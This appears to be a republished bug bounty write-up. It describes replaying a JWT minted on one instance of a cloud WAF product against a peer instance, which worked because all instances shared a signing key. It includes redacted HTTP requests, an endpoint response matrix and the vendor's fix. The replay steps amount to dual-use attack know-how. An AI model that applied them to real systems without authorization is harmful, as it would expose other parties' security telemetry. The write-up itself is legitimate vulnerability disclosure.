# Cross-Instance JWT Trust

- **Source URL:** https://medium.com/@abdoalkaser53/cross-instance-jwt-trust-how-one-signing-key-broke-tenant-isolation-across-an-entire-waf-fleet-a100b5e68674
- **Fetched from:** https://medium.com/feed/@abdoalkaser53
- **Fetched:** 2026-12-17
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/15051 (id 15051)
- **Method:** medium-rss-content readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
**Program:** ████████████ (Cloud WAF/NGFW vendor)

**Report:** #█████ | **Status:** Accepted | **Severity:** Medium

**CWE-347:** Improper Verification of Cryptographic Signature

### TL;DR

A cloud WAF/NGFW product runs multiple customer-facing instances (referred to here as the **attesting instance** and the **trusting instance**). All instances shared a single ES256 JWT signing key, and access tokens carried no aud, iss, or instance-binding claim. The result: a token minted on one instance was accepted as valid on every other instance — a textbook authentication boundary break in a product whose entire purpose is enforcing boundaries.

### Background

While mapping the vendor’s public-facing instances, I noticed each exposed instance ran an independent login flow but shared API paths and response shapes — a pattern that often hints at shared backend infrastructure. If the backend is shared, the question becomes: is trust shared too?

### Steps to Reproduce

**1. Authenticate to the attesting instance using published demo credentials**

http

POST /api/ptaf/v4/auth/refresh\_tokens HTTP/1.1

Host: ████-██.████████.██

Content-Type: application/json

`{"username":"demo","password":"<published demo password>","fingerprint":"<32hex>"}`
http

HTTP/1.1 201 Created

{"access\_token":"eyJ...","refresh\_token":"eyJ..."}

**2. Exchange for a tenant-scoped access token**

http

POST /api/ptaf/v4/auth/access\_tokens HTTP/1.1

Host: ████-██.████████.██

Content-Type: application/json

`{"refresh_token":"<refresh_token>","tenant_id":"beed2f5a-...","fingerprint":"<32hex>"}`
Decoded token — no aud, no iss, no instance-binding claim anywhere:

json

// header

{"typ":"JWT","alg":"ES256"}

// payload (truncated)

{

"user": {

"id": "52c7abf3-...",

"username": "demo",

"email": "demo@████████.██",

"permissions": \[ ...19 entries... \],

"tenant\_id": "beed2f5a-\*\*\*\*-\*\*\*\*-\*\*\*\*-057d3896a56f"

},

"life\_time": 600,

"exp": 1791286509,

"jti": "55680d8a-..."

}

**3. Replay the token against a different, “trusting” instance**

http

GET /api/ptaf/v4/about/versions HTTP/1.1

Host: ████.████████.██

Authorization: Bearer \<attesting-instance token>

http

HTTP/1.1 200 OK

{"data":{"ptaf\_deploy":"█.█.█.████","ptaf\_rule\_set":"█.█.█.██████","infra":"█.█.█.████"}}

Accepted. Not a 401, not a 403 — a clean 200 from an instance I never logged into.

**4. Read protected security-event telemetry on the trusting instance**

http

POST /api/ptaf/v4/threats/events/events\_query HTTP/1.1

Host: ████.████████.██

Authorization: Bearer \<foreign access\_token>

Content-Type: application/json

```
{"fields":["timestamp","rule_name","event_severity","request_uri","client_ip"],
 "timerange":{"start":<now-86400>},"page":{"length":5}}
```
http

HTTP/1.1 200 OK

{"items":\[

{"event\_severity":"high","client\_ip":"\*.\*\*.252.73","request\_uri":"/demo/search/?q=...","rule\_name":"Demo — Error-based SQL injection","timestamp":1791289687.06},

{"event\_severity":"high","client\_ip":"\*\*\*.\*\*.145.194","request\_uri":"/demo/search/?q=...","rule\_name":"Demo — Error-based SQL injection","timestamp":1791289684.75},

...

\]}

http

POST /api/ptaf/v4/threats/events/count\_query HTTP/1.1

http

HTTP/1.1 200 OK

{"items":\[{"count":120254}\],"total":1}

### Proving It Wasn’t a Fluke

A control matrix across every token variant made the pattern unambiguous:

Token variant/about/versions/threats/events/count\_querynone403403garbage401401payload-tampered (same sig)—401HS256 junk signature—401**foreign (genuine ES256)200200**

Full 14-endpoint sweep on the trusting instance:

GET  /auth/account                          | none=403 garbage=401 foreign=404

GET /auth/roles/templates/operator | none=403 garbage=401 foreign=403

GET /auth/permissions | none=403 garbage=401 foreign=403

GET /auth/agreements/current | none=403 garbage=401 foreign=403

GET /about/versions | none=403 garbage=401 foreign=200\*

GET /config/features | none=403 garbage=401 foreign=200\*

GET /config/configuration\_statuses/last | none=403 garbage=401 foreign=404

GET /config/ptaf\_installations | none=404 garbage=404 foreign=404

GET /security/objects/rulesets | none=200\* garbage=200\* foreign=200\*

GET /security/rulesets | none=200\* garbage=200\* foreign=200\*

GET /notifications | none=200\* garbage=200\* foreign=200\*

GET /syslog\_profiles | none=200\* garbage=200\* foreign=200\*

GET /threats/aggregation\_events/meta/count | none=401 garbage=401 foreign=200\*

POST /metrics/scalar | none=405 garbage=405 foreign=405

The one failure on a privileged endpoint (/auth/account → 404 reference\_not\_exist) is a **local-user lookup failing**, not a signature rejection — every cryptographic check passed. The trust boundary wasn't partially soft; it was absent.

**PoC chain:** xtrust.py issues and replays a single token across variants (garbage, tampered payload, HS256 junk, fresh refresh); xmatrix.py automates the full control matrix above; xdata.py / xupgrade.py / xfinal.py form the consolidated proof chain pulling live telemetry.

### Impact

With the foreign token, I could read security-event telemetry on the trusting instance that had nothing to do with the account I’d authenticated with — 120k+ rows including client IPs, request URIs, and rule names.

Because the trusting instance enforces the *foreign* token’s embedded permission set rather than its own, any identity provisioned with elevated access on one instance would carry that access to every peer instance — a privilege bridge that scales with fleet size. Since different product versions interoperate, an older instance with a smaller fix history will accept tokens minted on a newer one.

**Vendor’s assessment, for balance:** The security team confirmed cross-instance acceptance and shipped a fix (per-instance signing keys), but rated it Medium — correctly noting the PoC didn’t demonstrate escalation beyond the token’s own permission level, nor access to a different tenant’s data. That’s a fair technical distinction worth keeping in any writeup: the architectural flaw was real and fleet-wide, but the *demonstrated* blast radius was bounded by what the demo account could already see.

### Timeline

- **Day 0** — Reported
- **+3 days** — Triaged, forwarded to vendor
- **+3 to +48 days** — Multiple follow-ups; limited vendor communication
- **+48 days** — Independent retest confirms fix is live (foreign tokens now rejected with 401 InvalidToken)
- **+70 days** — Report accepted, Medium severity, reward granted

### Root Cause & Fix

All instances shared one ES256 keypair with no instance-identity claim in the token. The fix: unique signing keys per instance, which implicitly breaks cross-instance replay since a token’s signature only verifies against its own instance’s public key.

### Takeaway

Shared signing infrastructure across logically separate tenants/instances is a single point of failure for *every* isolation guarantee the product makes — regardless of how airtight the rest of the authorization logic is. If you’re reviewing a multi-instance SaaS, always ask: is the trust boundary cryptographic (separate keys, aud/iss enforced) or just topological (separate URLs, same backend)?
